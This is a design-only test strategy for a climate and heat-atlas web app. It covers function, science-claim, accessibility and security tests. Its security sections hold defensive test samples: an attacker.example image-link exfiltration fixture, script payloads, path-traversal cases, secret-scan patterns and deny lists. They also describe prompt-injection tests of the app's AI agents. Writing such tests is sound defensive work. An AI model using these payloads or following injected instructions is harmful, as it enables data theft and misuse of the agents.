# Test strategy: function, science, accessibility, usability

> **Status: design only (Step 10 Round C, revision 1 after Vera's REVISE review), 2026-12-10. No app exists, so no test has run.
> Every count in this document is zero; nothing here is a result.** Author: Quinn (qa-accessibility-engineer). Review: Vera
> (security-engineer); re-review pending. The revision record is at the end (section 12).
> Binding sources: ADR-0008, ADR-0001, ADR-0009, ADR-0012 (kill switch, env before auth), ADR-0015 (job execution, HMAC
> invocation token, no automatic resume), ADR-0016 (proposal integrity), ADR-0017 (role-to-route, deny by default),
> `docs/security/kill-switch-decision-2026-12-10.md` (authoritative for T1-T10), `docs/security/threat-model-2026-12-10.md`,
> `docs/architecture/security-architecture.md` T1-T14 and section 5, `docs/research/scientific-uncertainty.md`,
> `docs/research-governance.md` sections 2 and 7, skills `automated-testing` and `accessibility-audit`. Tool facts come from `knowledge/qa-accessibility-engineer/`
> (Playwright and axe pages retrieved 2026-12-10 by the knowledge writer; I have no web access and re-verified nothing today).
> Test paths use the proposed layout (`tests/`, `pipeline/tests/`, `supabase/tests/`); none exists yet.

## 1. Principles

1. A test is "passed" only if it ran against what it claims to test. Mocked results are reported separately (section 9).
2. Choose the lowest layer that proves the behaviour; add an e2e test only for what a user sees.
3. Every control that matters has a test that **fails when the control is removed** (negative control, section 4.8).
4. Automated checks are partial. Zero axe violations is never "WCAG 2.2 AA conformant" (Playwright's and axe's own caveat).
5. CI runs without secrets. No test calls a live third-party API, the Claude API, or Supabase's built-in email sender.
6. A failing or flaky test is fixed or reported, never deleted or skipped to get green.

## 2. Test layers

| # | Layer | What it proves | Tooling (proposed) | Where | Live or mocked in CI |
|---|---|---|---|---|---|
| L1 | Unit | Pure logic: unit conversions (NWS degF/degC, Landsat scale factor), label builder, ACS MOE retention, allow-list, retry policy, claim linter | Vitest or equivalent (software-architect to choose) | `src/**`, `pipeline/tests/` | live (no dependency replaced) |
| L2 | Data contract | Each release file: columns, units, GEOID format (11-digit tract), vintage, sidecar metadata fields (source, retrieval date, version, units, resolution, transformations, limits), missing stays missing | pipeline tests against saved samples in `docs/research/samples/` | `pipeline/tests/` | live on saved samples; samples are fixtures, so say "fixture" in the report |
| L3 | Integration | Functions against a local Supabase stack: role matrix, kill-switch matrix, approval flow, HMAC invocation tokens | local Supabase CLI stack | `tests/integration/` | live against local stack for the property under test; Claude and GitHub replaced, classified per section 9 |
| L4 | pgTAP / RLS | Per role (`anon`, `authenticated` with no `user_roles` row, `user`, `researcher`, `reviewer`, an unknown role string, `super_admin`; ADR-0007 as amended, ADR-0017) allowed and denied reads and writes on every table, plus catalog tests (4.2) | pgTAP | `supabase/tests/` | live |
| L5 | Playwright e2e | User flows in a real browser, Chromium and WebKit | `@playwright/test` | `tests/e2e/` | live; network to third parties blocked |
| L6 | Axe scan | Automatable WCAG failures on every route and key state | `@axe-core/playwright` `AxeBuilder`, tags `wcag2a, wcag2aa, wcag21a, wcag21aa, wcag22aa` | `tests/a11y/` | live |
| L7 | Visual regression | Unintended layout, legend, colour-scale and label changes at 320, 768, 1280 CSS px | Playwright screenshots, per-browser baselines | `tests/visual/` | live; baselines are reviewed by Sable |
| L8 | Offline / PWA | Manifest fields and icon sizes; shell loads offline; last-viewed data shows its date; authenticated responses never cached; update flow | Playwright with `context.setOffline`, manifest validator | `tests/pwa/` | live in Chromium and WebKit; install on a device is manual (section 7) |
| L9 | Security-adjacent (a tag across L1, L3, L4, L5 and CI scans, not a separate runner) | Role escalation, 401/403 role matrix, allow-list, kill switch T1-T10, approval integrity, harness and renderer safety, bundle and repository secret scans, CI integrity lint, mutation controls | Vitest, pgTAP, integration, Playwright, CI scans | `tests/security/` and `supabase/tests/` | classified per test by section 9 (a replaced dependency is not automatically "mocked") |
| L10 | Science | Section 3 | Playwright + unit linter | `tests/science/` | live |
| L11 | Manual and usability | Keyboard, screen reader, usability sessions | human | `docs/qa/` records | n/a |

ADR-0008 required checks map onto these: build and typecheck (not a layer; CI step), L1, L4, L5 (Chromium and WebKit), L6, L8
manifest part, allow-list diff check and bundle secret scan (L9), plus L2 from deployment-architecture section 2. This strategy
adds **L3 integration including all L9 security tests** as a required check (section 8, item 5); ADR-0008 does not list it, so
it needs the amendment in decision D5.

### 2.1 Function tests by module (Release 1 build plan, step 12A)

- **Climate dashboard:** observations, reanalysis, forecasts and projections are visibly different panels; projections render as a
  range across models and scenarios, never one line; API failure shows an error state and the last cached value with its date;
  missing data renders in the data-state words of `docs/product/page-specs.md` section 1.3 (for example "Suppressed", "No data"), not zero or interpolated.
- **Heat atlas:** layer switch updates legend, units, source, date and resolution together; tract details panel equals the same
  tract's row in the data table; surface-temperature layer is titled "land surface temperature".
- **Explorer:** method warning present; no causal wording (L10); no rank column, "worst" sort or ordinal rank on health risk
  (S4; LST sort rule per auditor ruling 1: default tract-id order, no sort until D15c, V6 and V7, never on a single-summer snapshot).
- **Adaptation lab:** each intervention shows mechanism, grade, measured or modelled, place, citation; cost shown only with a source;
  comparison view keeps the grade framework next to each grade.
- **Evidence library:** filters (division, year, design, evidence class, geography) return counts equal to a direct query of the
  mirror; every record has a DOI link or a stated reason it has none.
- **Transparency pages and footer:** all eight pages reachable from the footer on every route.
- **Agents (Release 2):** `super_admin` only; `user`, `researcher`, `reviewer` and unknown roles get 403 (ADR-0017; section 4.8).

## 3. Science tests

These make the claim rules executable. They are a **floor**: the methodology auditor still reads every on-screen claim, and a green
science suite is not scientific validity. Rules are lifted from `scientific-uncertainty.md` sections 1, 2, 4 and 5; if that file
changes, the tests change in the same PR (CI check proposed: a changed rulebook with unchanged `tests/science/` fails).

### 3.1 How they work

A Playwright crawl visits every route and state (including empty, error, offline) at 320 and 1280 px, extracts visible text,
`aria-label`s, chart alt text, table captions and tooltips, and feeds it to the linter in `tests/science/`. The linter and its
word lists are unit-tested with fixtures of known-bad and known-good sentences so that **the linter itself fails when a rule is
loosened** (negative control).

### 3.2 Automated checks

| ID | Rule (source) | Check | Fails when |
|---|---|---|---|
| S1 | LST is never air temperature (sect. 2, sect. 4) | Any element whose data attribute `metric` is `lst` must have visible text containing "land surface temperature" or "LST" with a "surface" definition within the same component; text patterns such as "air temperature" or "feels like" near an LST value are flagged; "temperature" unqualified next to an LST layer is flagged | LST value or layer titled "temperature", "heat", "air", "feels like" without the qualifier |
| S2 | Five labels on every number (sect. 1) | Every numeric display component must render the five labels (metric, data type, place and scale, time, uncertainty) in its DOM, or a visible "details" control that reveals them within one activation; crawl asserts none is empty; uncertainty may be the literal "not quantified" but not blank | any displayed number lacks a label; a label is blank, "N/A" or "unknown" |
| S3 | Machine-readable provenance | Each number carries `data-metric`, `data-datatype`, `data-scale`, `data-time`, `data-uncertainty` (design requirement on engineers); linter compares DOM labels with the sidecar metadata of the release file | label differs from sidecar; a number has no sidecar entry |
| S4 | No ranking of neighbourhoods by health risk or by a single-summer LST (build plan item 3; sect. 2 "area estimate"; auditor ruling 1, `docs/research/audits/step10-rulings-2026-12-10.md`) | **Firm part:** no "top N", "worst", "hottest", "most at risk", ordinal rank or league-table component for a health-risk, vulnerability or LST field; text patterns ("ranked", "highest risk neighbourhood") flagged. **LST ruling (1a-1l):** (1) default row order is tract id on every layer; (2) no LST sort control (plain-text header, no disabled control, no `aria-disabled`) unless D15c adopted, V6 passed and V7 recorded; until D15c is decided the test expects no control (fail closed); (3) never a sort control on a `single_season_snapshot` layer, whatever else passes; (4) where not offered, the header is linked by `aria-describedby` to the exact note "Sorting is not offered for this layer: one summer of satellite data is not enough to put tracts in order." (multi-season layer awaiting the gate: "... the ranking has not yet passed its stability check."); tract id, name and county columns stay sortable; (5) no ordinal rank number in table, sheet or download; bands read "Band k of K"; (6) bands are built from simulated (scene-bootstrap) rank distributions, never interval overlap; Theo sets the method and thresholds; the test checks the band-method field and fails on overlap-derived bands; within a band rows are ordered by tract id; (7) suppressed, `no_land` and cloud-contaminated rows are grouped after banded rows under their 1.3 state text; (8) any sorted view shows the fixed note "Sorted by land surface temperature (surface, not air temperature), <years>, in bands. Tracts in the same band cannot be told apart. This is not a measure of danger or of the air temperature residents feel." and the words "hottest", "top" and "worst" do not appear; (9) a download of a sorted view has band column, band method and the note, and no rank column; (10) tract sheet shows "Not ranked: <reason>" on a snapshot or ungated layer; (11) map classes on a snapshot layer use fixed-interval degC breaks, never quantiles (ADR-0014 M4; Sable sets values). Canopy and impervious sorting: bands rules (5)-(9) apply; no stability gate defined yet. Fixtures are `mock_` layers until D15c, V6 and V7 exist | any rank or sort by a health-risk field; any LST sort control on a snapshot or ungated layer; any ordinal rank; default order not tract id; bands from interval overlap; fixed note or sorting-not-offered note missing or altered; "hottest", "top" or "worst" present; rank column in a download. Sorting an evidence library by year is allowed |
| S5 | No individual claims from area data (sect. 4) | Text near tract values may not use second person ("you face", "your home is at risk") or "residents of X are/will"; resident address lookup must say the value describes the tract | pattern found; lookup result lacks the "area estimate, not about any household" notice |
| S6 | Association is not effect (sect. 2) | In explorer and report text: "effect", "impact", "causes", "leads to", "because of" flagged unless inside a quotation of a cited study or a modelled-intervention tag | flagged word in an unquoted, non-modelled context. Allow-list entries need a reviewer note |
| S7 | Projection is a range (sect. 2) | Any element with `datatype=projection` must show at least a low-high pair (or model spread) and the scenario names; a single projected number fails | single value, or no scenario |
| S8 | Forbidden statements (sect. 4) | Phrase list from section 4 (e.g. "35 °C wet-bulb ... survival limit", "40% canopy" as proven threshold, "redlining caused", "reduced deaths" for cooling centres, "excess heat deaths" without "county estimate; method not published", Florida heat dollar costs as observed) | any match outside an explicit "what we cannot say" block |
| S9 | Intervention claims tagged (sect. 2, 5) | Every intervention claim carries a `measured` or `modelled` tag and a place; `modelled` items never display a grade above "low" | tag missing; modelled with grade moderate or higher |
| S10 | Grades come from the audited table | Every displayed grade (and framework name) is compared with the grade in `docs/research/evidence-register.csv` (and the intervention grades file `docs/research/audits/intervention-grades-2026-12-10.md` once the methodology auditor confirms which is the audited source; see decision D3). The build fails if the UI string differs, a grade has no `claim_id`, or the grade framework is absent. Wording per auditor ruling 3: the badge label reads "Certainty of evidence: <grade>" and card line 1 "Certainty that <graded question>: <grade> (<n> studies). GRADE-style, project rule."; the strings "Evidence grade", "Quality", "Strength" and "Confidence" never appear as a grade label, nor does bare "Certainty: <grade>"; the framework line never says "ROBINS-E"; "Navigation Guide" is absent from the badge; `confidence` register field never displays. Grades are rendered from data, never typed into components: a lint rule forbids grade literals ("high", "moderate", "low", "very low") in component source | mismatch, missing id, hand-typed grade, "not graded" shown as a grade, a forbidden grade label |
| S11 | Evidence quality next to the claim, not in a footnote (sect. 6) | The grade element is in the same container as the claim text | grade is only reachable from a footnote or separate page |
| S12 | Dated policy facts | Policy facts in the sect. 3 list show their date ("as of ..."); text with "currently"/"now" about policy lacks a date | undated policy statement |
| S13 | Citation integrity | Every `[source-id]` rendered resolves in `bibliography.json`; DOI link present or stated absent | unresolved id |
| S14 | Missing data stays missing | Fixture release with null cells: UI shows the section 1.3 state words ("Suppressed", "No data", etc.) with reason in map aria text and table, no zero, no fill colour from the class scales (neutral grey only), legend lists every state even if unused; the legend and table strings must be identical to page-specs 1.3 (strings still unconfirmed by Sable, see round-c-rereview) | null rendered as 0 or as a scale colour |
| S15 | Units | Unit strings from a controlled list; Fahrenheit vs Celsius not mixed within one chart; NWS values converted once (unit test with the saved sample) | mixed or unlabelled unit |

### 3.3 Not automatable (reported as "not run, manual")

Whether a sentence is *true*, whether a caveat is *sufficient*, whether a chart implies causation visually, and the 30-claim random
trace in the release audit (build plan step 14, item G). These belong to the methodology auditor. QA reports them as "not covered
by automation".

## 4. Layer details

### 4.1 Unit and data contract
- Parse every saved sample in `docs/research/samples/data-sources/`. Assert unit conversions with known inputs, ACS margins of error
  retained, GEOID 11 digits as strings (leading zeros kept), vintage present, sidecar fields complete.
- Impossible values (negative counts, LST outside a stated plausibility window, percentages above 100) fail the contract; the
  window values are the data-pipeline engineer's to set, not mine.
- These tests run on fixtures. In reports they are "live on fixture data", never "live API".

### 4.2 pgTAP / RLS
- Roles under test (ADR-0017): `anon`, `authenticated` with no `user_roles` row, `user`, `researcher`, `reviewer`, an unknown role string,
  `super_admin` (the step-11 roles; ADR-0007 as amended). Non-admin roles are all denied admin tables and routes (TM-A4).
- For each table and each role: select, insert, update, delete allowed or denied, per `docs/architecture/security-architecture.md`.
- `anon` and `authenticated` have no access to admin tables; `service_role`-only objects unreachable with the publishable key.
- Roles are read from the server-side table, not a client claim (see the metadata-forgery test in 4.8, row R3).
- **Denied writes (pgTAP):** a non-admin cannot insert or update their own `user_roles` row; cannot write `app_settings`
  (flipping the database kill flag); cannot call `admin_stop_agents`, `admin_resume_agents` or the role-grant RPC. Each is a
  separate test.
- **Two-user isolation:** user A against user B's rows for select, update and delete; insert with `user_id = B` is rejected
  (`WITH CHECK`). Workspace tables get the same set once they exist.
- **Realtime (TM-A5, platform behaviour unverified, so it must be tested):** a `user` subscribed to `agent_jobs` receives no
  rows. Runs against the local stack; if the local stack cannot show Realtime behaviour, the report says "not run".
- **Catalog tests (fail if a future migration forgets the control; none depends on a table list written in advance):**
  1. every table in an exposed schema has `rowsecurity = true` (query `pg_class`/`pg_tables`);
  2. (12A item: vacuous until a view exists and no mutant covers it yet; add the view mutant in step 12A) every view in an exposed schema is `security_invoker` (an ordinary view runs as its owner and can bypass RLS; Vera
     flagged this as unverified against current Supabase docs, so the test is written from the docs and records the doc date);
  3. every `security definer` function has a fixed `search_path` in `proconfig` (TM-A2);
  4. `audit_log` has no UPDATE or DELETE privilege or policy for any role, and the hash-chain verifier (security-architecture
     T9) detects a tampered row.
- **Negative controls (mutants; a mutant is a deliberate break applied in a throwaway database, and each must turn a
  specified test red):** dropping a policy is **not** a useful mutant, because with RLS on it leaves the table deny-all and
  every denial test stays green. Mutants are therefore:
  | Mutant | Must turn red |
  |---|---|
  | `ALTER TABLE ... DISABLE ROW LEVEL SECURITY` on an admin table | the denial tests for `anon`, `authenticated`, `user`; catalog test 1 |
  | replace one policy with `USING (true)` | the two-user isolation and non-admin denial tests for that table |
  | `GRANT` write on `user_roles` or `app_settings` to `authenticated` | the denied-writes tests |
  | recreate a view without `security_invoker` | catalog test 2 |
  | create a table in an exposed schema with RLS off | catalog test 1 |
  | `security definer` function without `search_path` | catalog test 3 |
  Mutants run in the mutation job (4.8.1), never in the normal suite. The "allowed" tests going red when a policy is dropped
  is a different check and is not counted as a control for denial.

### 4.3 Playwright e2e
- Projects: Chromium and WebKit (required), plus mobile device profiles in section 8. `forbidOnly` on in CI; retries at most 1;
  trace `on-first-retry` (knowledge doc 01). A test that passes only on retry is `flaky` and reported as such.
- Third-party hosts blocked by `page.route`; basemap and API responses come from fixtures. Classification follows section 9
  (by what the claim depends on): a test of layout, focus, keyboard or an axe scan with a substituted tile response is **live
  for that property**, and the report lists the substituted dependency. A test whose claim is about the content or behaviour
  of the substituted response (for example "the app shows the live NWS alert") is `[mock]`. Every test using `page.route`
  carries a marker, `[mock-dep: <what>]` or `[mock]`, and a lint enforces it (section 9).
- Core journeys: section 6 scripts.
- Failure injection: API 500, API timeout, empty dataset, partial dataset, stale data (older than the stated freshness),
  CSP violation observed, and offline.

### 4.4 Axe
- Every route and state in the route list (home, climate dashboard, atlas, atlas with tract panel open, explorer, adaptation lab with
  comparison, evidence library with filter and a record open, each transparency page, install help, sign-in, workspace, agents,
  each of those offline, each error state, each dialog and sheet open, light and dark, 320 and 1280 px).
- Tags exactly: `wcag2a, wcag2aa, wcag21a, wcag21aa, wcag22aa`. Shared fixture so tags and exclusions are in one place.
- Zero violations. `incomplete` results are not ignored: each becomes a manual-checklist item. Exclusions need a written reason and a
  reviewer; a count of exclusions is reported.
- Attach the full results JSON to every run.
- Axe has no `wcag22a` tag, so 3.2.6 and 3.3.7 (Level A) and most of 2.4.11, 2.5.7 are manual (accessibility-requirements.md).

### 4.5 Visual
- Baselines per browser and viewport, committed, reviewed by Sable on change. Masks only for dates and counts.
- Specific assertions beyond pixels: legend present with units, "no data" swatch present, focus ring visible on first focusable
  element, glass panels over the map tested at the lightest and darkest basemap positions (contrast sampled; see requirements 1.4.3).
- A visual diff never auto-updates in CI.

### 4.6 Offline and PWA
- Manifest: `name` or `short_name`, 192 and 512 icons, `start_url`, served over HTTPS (ADR-0008).
- Offline: shell loads; cached public pages open; last-viewed data shows its retrieval date and "offline" notice; atlas falls back to
  the table; `/api/*`, auth and Supabase responses never in any cache (assert cache contents); signing out clears private state;
  a new service worker version prompts instead of silently swapping mid-task.
- Not testable in CI: real install on iOS (Share, Add to Home Screen) and Android, behaviour of an installed app under real
  low-storage eviction. Marked "not run" until a device is used.

### 4.7 Visual and performance budget
Performance is not my layer in step 14 (F), but I propose one CI assertion: first-load JS and tile/data bytes under a budget the
netlify-engineer and Juno set; the number is theirs.

### 4.8 Security-adjacent tests (L9, with Vera)

Every test here must fail when its control is removed. "Switch ON" means agents **stopped**; "switch OFF" means agents
**allowed** (ADR-0012 and the kill-switch decision, "Terminology"). Where a response is quoted, the pre-authentication body is
`{"error":"unavailable"}` and the post-authentication database-flag body is `{"error":"disabled"}`; they are different
responses and the tests assert both. None has run; Anthropic and GitHub dependencies are replaced and classified per section 9.

#### 4.8.1 Mutation job (negative controls)

A negative control is a deliberate break (a mutant) applied to a copy of the code or database; the matching test must turn
red. Applying the mutant is not itself the test. The mutation job runs the mutants in a throwaway checkout and local stack and
asserts the named test fails; if a mutant leaves the suite green, the job fails. Results are reported as their own class
("mutation control: killed / survived / not run"), never mixed into the passed count.

- **Where and when:** a separate CI job on a throwaway checkout. Cadence is **open (owner decision D9)**: per PR touching
  `netlify/functions/_lib/**`, `supabase/**` or the allow-list file, and nightly on `main`, or nightly only (credit and
  minutes trade-off, Vera's m5). Until the owner decides, the mutation job is not in the required-check list and is "not run".
- The job file lives under `.github/` (owner-only); I specify it, the netlify-engineer or owner adds it through Kai.

#### 4.8.2 Role-to-route matrix (ADR-0017; L3)

- Routes from the ADR-0017 table: `POST /api/agents/chat`, `/api/jobs` (enqueue and status), `POST /api/proposals/:id/approve`,
  `GET` and `POST /api/admin/kill-switch`, and every other function endpoint (the matrix is generated from the enumerated
  function list, so a new function without a row fails).
- Callers: anonymous, malformed token, expired token, wrong-project token, **metadata-forged** (see below), `user`,
  `researcher`, `reviewer`, unknown role string, `super_admin`. Expected: the first four `401`; `user`, `researcher`, `reviewer`, unknown and
  metadata-forged `403`; `super_admin` allowed (subject to the kill switch). The role check uses an explicit allow-set per
  route and never "role is not user" (ADR-0017 item 3); a fixture with an unknown role string guards that.
- **Metadata forgery:** a user calls `auth.updateUser({ data: { role: 'super_admin' } })` on themselves, holds no
  `user_roles` row, and still gets `403` on every admin route. (That a user can write their own `user_metadata` is stated by
  Vera as unverified here; I verify it against current Supabase docs before writing the test, and the test is written to
  pass regardless of the answer.)
- The `/agents` UI page is **not** the target: hiding a page is cosmetic. The target is the function endpoints and the
  database. A UI test only checks that the page offers nothing to a non-admin.
- Negative control (mutant): delete the role check in `_lib/auth.ts`, or replace the allow-set with "not user" -> the matrix
  goes red for `researcher`, `reviewer`, unknown, metadata-forged.

#### 4.8.3 Kill switch: tests T1 to T10 from the decision, verbatim, with on/off terms (L1, L3, static)

Imported from `docs/security/kill-switch-decision-2026-12-10.md` section 7. Anthropic and GitHub are replaced by spies and
recorded responses; whether that makes a test "mocked" follows section 9 (the property under test, for example "zero Anthropic
calls", is live; the replaced dependency is listed).

- **T1 Unit `parseAgentsEnabled`:** `"true"` gives allowed (switch OFF). `undefined`, `""`, `"false"`, `"TRUE"`, `" true"`,
  `"true\n"`, `"1"`, `"yes"`, `"on"`, `"null"` give stopped (switch ON). A getter that throws gives stopped.
- **T2 Integration matrix** (local Supabase stack with real Auth; Anthropic and GitHub replaced), for each covered sync route:
  callers {anonymous, malformed token, expired token, `user`, `researcher`, `reviewer`, `super_admin`} x environment {`true`, `false`, missing,
  and every malformed value from T1} x database flag {on, off, unreachable}.
  - Environment not exactly `true` (switch ON): `503` with identical body bytes for every caller, **zero** calls to the Auth
    spy, the database spy, Anthropic and GitHub. Byte-compare the generic `503` (status, body and headers) across callers so
    the oracle carries one bit and no more; there is no `Retry-After`, reason, time or deploy id.
  - Environment `true` (switch OFF): anonymous, malformed and expired give `401`; `user`, `researcher` and `reviewer` give `403` whatever
    the database flag says; `super_admin` gets `200`/`202` (flag on), `503 {"error":"disabled"}` (flag off) or
    `503 {"error":"unavailable"}` (`app_settings` unreachable).
  - **Both switches must agree:** the database flag cannot re-enable what the environment stopped (environment ON, flag
    allowed: still `503`, zero spy calls), and the environment cannot re-enable what the flag stopped (environment OFF, flag
    off: `503 disabled` for `super_admin`).
  - **No `audit_log` row** is written for a request rejected at step 1 (environment) or step 2 (authentication); a database
    spy and a row count both assert this.
  - Function response headers on every case: `Cache-Control: no-store`, `X-Content-Type-Options: nosniff`,
    `Content-Type: application/json`, set in function code (decision section 4).
- **T3 Exempt endpoint (`admin-kill-switch`):** anonymous `401`, `user`, `researcher` and `reviewer` `403`, `super_admin` `200` in every
  environment state; turning a flag on while the environment is ON (stopped) reports `effective: false`; turning a flag off is
  always allowed. Includes the ADR-0012 item 9 pre-filter: a missing or malformed bearer returns `401` with zero Auth calls,
  and no audit row on any failure.
- **T4 Background mid-run:** a running job; flip the database flag between two replaced Claude calls. Expected: no further
  Anthropic call, job `cancelled`, lease released, one audit row, no self-invocation.
- **T5 Retry after error:** the first invocation throws (replaced Anthropic `500`); the switch goes ON; the simulated retry
  makes no Anthropic call, returns normally, and `attempts` is not incremented (the switch is checked before the claim).
- **T6 Dispatcher:** switch ON gives zero worker invocations; switch OFF with pre-kill jobs gives zero claims of those jobs
  (ADR-0015 `agents_resumed_at` compared with `coalesce(requeued_at, created_at)`); **no automatic resume:** after
  `admin_resume_agents()` nothing is claimed unless a `super_admin` re-queues it (`requeued_at`).
- **T7 Coverage (static, a required unit-check test):** enumerate `netlify/functions/*.mts`; each must declare
  `killSwitch: 'agents' | 'proposals' | 'exempt' | 'public'`; `exempt` must equal exactly `{admin-kill-switch}`; `public`
  functions must meet ADR-0012's `public` rules (no secret-bearing imports, fixed hosts, no database write); the first
  statement of every covered handler is the guard.
- **T8 Egress:** with `ENV_OK` false, `_lib/anthropic.ts` and `_lib/github.ts` write calls throw before `fetch` (fetch spy
  count 0).
- **T9 PR background:** switch ON before create-ref gives no ref and no PR; stopped between ref and PR gives a ref, no PR and a
  `failed` status with reason `kill_switch` (GitHub replaced with recorded responses, so the sequence is **mocked** and
  proves our ordering, not GitHub's behaviour).
- **T10 Bundle and source:** `AGENTS_ENABLED` does not appear in `src/` or in the built client bundle (see 4.8.8 for the
  scan mechanics).
- **ADR-0015 token tests (L3):** HMAC `X-Invocation` token with the wrong key, expired, wrong step, wrong purpose or target,
  and replay after claim (only the idempotent claim is reachable); comparison is constant-time (asserted by using the
  timing-safe primitive, not by timing). Claim order: switch ON gives `attempts` unchanged.
- **Manual at step 13 (owner, on the deployed site; `manual, owner evidence`, section 9.1):** (a) change the variable without
  redeploying, expect no change (K1); (b) redeploy, time it, expect `503`; (c) roll back to a deploy built with `true` and
  record whether the environment layer re-enables (K2); (d) pause behaviour if testable. Recorded in `docs/security/`.

**Negative controls (mutants), each killing a named test:**

| Mutant | Must turn red |
|---|---|
| move the guard after `getUser` in one covered function | T2 (Auth spy count > 0 with switch ON) and T7 (first statement) |
| replace the exact-match parse with a truthy parse (`Boolean(v)`, `!== 'false'`) | T1 |
| delete the `ENV_OK` check in `_lib/anthropic.ts` or `_lib/github.ts` | T8 |
| drop one function's `killSwitch` declaration, or add a second `exempt` | T7 |
| claim before the switch check | T5 (`attempts` incremented) |
| let the database flag override the environment (OR instead of AND) | T2 "both must agree" |
| write an `audit_log` row at step 1 or 2 | T2 no-audit assertion |
| resume sets pre-kill jobs eligible | T6 |

#### 4.8.4 Allow-list (L1 plus L3 plus CI; security-architecture section 5)

The cases below cover all of section 5, not a subset. Each case is run at **three enforcement points**: (1) proposal creation
(tool schema and server), (2) approval (`allowlist.ts`, authoritative), (3) the CI `allowlist-check` job.

- **Deny (always wins):** `.github/**`, `netlify.toml`, **all of** `netlify/**`, **all of** `supabase/**`, `pipeline/**`,
  `package.json`, every lockfile, `public/sw.js`, `**/*.env*`, `**/.npmrc`.
- **Deny by default (unlisted):** `scripts/verify_citations.py`, `.claude/hooks/agent_guard.py`, `CLAUDE.md`,
  `docs/roster/roster.json`, `CODEOWNERS`.
- **Deny-wins over allow:** `docs/research/x.env.md` (matches an allow glob and a deny glob; denied).
- **Canonicalisation:** `..` and `%2e%2e`, backslashes, a leading `./`, absolute paths, case variants (`.GitHub/workflows/x`),
  trailing slash, NUL byte, duplicate paths in one proposal, a path that resolves differently after normalisation.
- **Limits and modes:** more than 20 files, a file over 200 KB, binary content, modes `100755`, `120000` (symlink), `160000`
  (submodule).
- **"New tests only":** a proposal that modifies an existing `tests/e2e/**` file is denied; a new file is allowed.
- **Allowed set still works:** each allow glob accepts one representative path (so a deny-everything bug is caught).
- **Approval re-check:** insert a row that skipped the creation check, through a service-role fixture, and approval must refuse it.
- **CI `allowlist-check`:** a test PR that edits the allow-list file **and** a denied path must still fail, proving the
  base-branch copy is what runs. (Run in a throwaway repository or as a recorded fixture; whichever it is, the report says so.)
- Negative control (mutant): remove one deny entry or change deny-wins to allow-wins -> the matching case goes red.

#### 4.8.5 Proposal integrity and PR creation (ADR-0016 and github-pr-flow; L3)

- **Double approval, in parallel:** two approve requests sent concurrently over two real Postgres connections to the local
  stack; exactly one row updated, exactly one worker invocation, one PR. A sequential test does not satisfy this row.
- `diff_sha256`: hash stable across JSON key order and file order; approve with a stale hash gives `409` and nothing is
  invoked; mutate the diff after approval and the worker's recompute mismatch fails the proposal; `UPDATE` of `files`,
  `diff_text`, `diff_sha256`, `base_commit_sha`, `title`, `rationale`, `agent_job_id` raises, **even for the service role**.
- PR body holds ids, paths, hash, agent, model id, job id and the capped rationale only, with a secret scan; never fetched text.
- GitHub sequence (recorded, **mocked**): tree creation always passes `base_tree`; a `422` on create-ref stops the flow; a
  static test that no ref update sends `force: true`. One live throwaway `agent/test-*` PR at step 12B is still required to
  show GitHub's real behaviour, and until it exists, "GitHub behaviour: not run".
- Status sync: `GET pulls/{n}` updates `merged` or `closed` (recorded, mocked).
- Spend and concurrency: parallel requests against the per-user daily limit (TM-J4, atomic increment, never exceeds the limit);
  an Anthropic `400` at the spend cap is not retried (TM-J2).
- Negative controls (mutants): remove `base_tree` -> the recorded-sequence test red; drop `AND diff_sha256=$2` from the
  approve statement -> the stale-hash test red; remove the immutability trigger -> the `UPDATE` test red; make approve a
  read-then-write -> the parallel test red.

#### 4.8.6 Harness and prompt injection (split in two; TM-P1 to TM-P8)

- **(a) Deterministic harness tests, live for the property** (the model is replaced by recorded output; the claim is about our
  code, not about the model):
  - the reader tool list excludes `propose_change` (mutant: grant it in a fixture -> red);
  - a recorded malicious `tool_use` of `propose_change` coming from a reader turn is rejected by the server;
  - fetched text is wrapped in a delimited, hashed block with URL and hash;
  - the summary schema rejects instruction-bearing or over-length free text (TM-P2);
  - every file under `src/agents/prompts/**` contains the untrusted-data clause (TM-P6; mutant: remove it -> red);
  - a recorded `refusal` sends the job to `waiting_review`, with no retry on another model (TM-P7, current rule while
    decision F is open);
  - recorded `end_turn`, `tool_use` and `max_tokens` handling.
- **(b) Live-model adversarial set** (injected-document cases, security-architecture T4): run at step 12B and on every prompt
  change. It is **not run in CI**, because CI has no secrets. It is never inferred from the recorded tests. A report of it
  states model id, date, number of cases and counts per outcome, and it is a sample, not proof of resistance. How it is run is
  **open (owner decision D7)**. Until then: "live adversarial set: not run".
- Conflict surfaced: the security architecture's T4(g) says "run in CI"; that cannot hold without a secret in Actions.

#### 4.8.7 Renderer, exfiltration and response headers (L5; TM-P3, T12)

Because Deploy Previews are off, agent content first renders in production, so renderer safety is proven by e2e in CI
(threat model section 4.6). Playwright with agent-output fixtures containing `<script>`, `<img onerror>`,
`![x](https://attacker.example/?d=...)` and `javascript:` links. Assert: zero requests to non-allow-listed hosts (a request
listener, not `page.route` alone); no script execution; every link has `rel="noopener noreferrer"`; the CSP header is present
with the expected `img-src` (self and the Supabase host); job-status live regions (A11Y-39) render model text as text, not
HTML. Function responses carry `Cache-Control: no-store`, `nosniff` and a JSON content type. Negative control: allow remote
images or HTML in the renderer fixture -> red.

#### 4.8.8 Secret scans (bundle, source, repository)

- **Bundle value-prefix scan** over all of `dist/`, including `.map` files, `sw.js` and HTML, for value patterns: `sb_secret_`,
  `sk-ant-`, `github_pat_`, legacy-key JWT prefix `eyJ` (with a length and three-segment shape to limit false positives, set
  with Vera), and the names `ANTHROPIC_API_KEY`, `GITHUB_TOKEN_AGENT`, `INVOCATION_HMAC_KEY`, `AGENTS_ENABLED` as a secondary
  check. A name-only grep is not accepted: a leaked Anthropic key is `sk-ant-...` and does not contain its variable name.
- **Front-end environment allow-list (static test):** front-end source (`src/**`) may reference only the allow-listed public
  variables (the Supabase URL and the `sb_publishable_` key) and never `AGENTS_ENABLED` or `INVOCATION_HMAC_KEY`. The HMAC key
  has no recognisable prefix, so only this name check can catch it. Any use of a bundler-exposed prefix for a secret name fails.
- **Why the CI scan alone is not enough:** CI builds without secrets, so a bundler-inlined secret is absent from the CI build
  and the CI scan is green by construction for TM-K1. Therefore the **same value-prefix scan also runs as a post-build step in
  the Netlify production build**, the only build that holds the values (on Free, variables cannot be scoped, so the production
  build sees every secret, ADR-0012 consequences). It fails the deploy. Adding that step is a `netlify.toml` change for the
  netlify-engineer.
- **Negative control through the real mechanism:** in a CI fixture build, set a fake `sb_secret_FAKE...` value in a
  bundler-prefixed variable and reference it from `src/`; the scan **and** the allow-list test must go red. Planting a fake
  string in an output file only shows that grep works and is not accepted as the control.
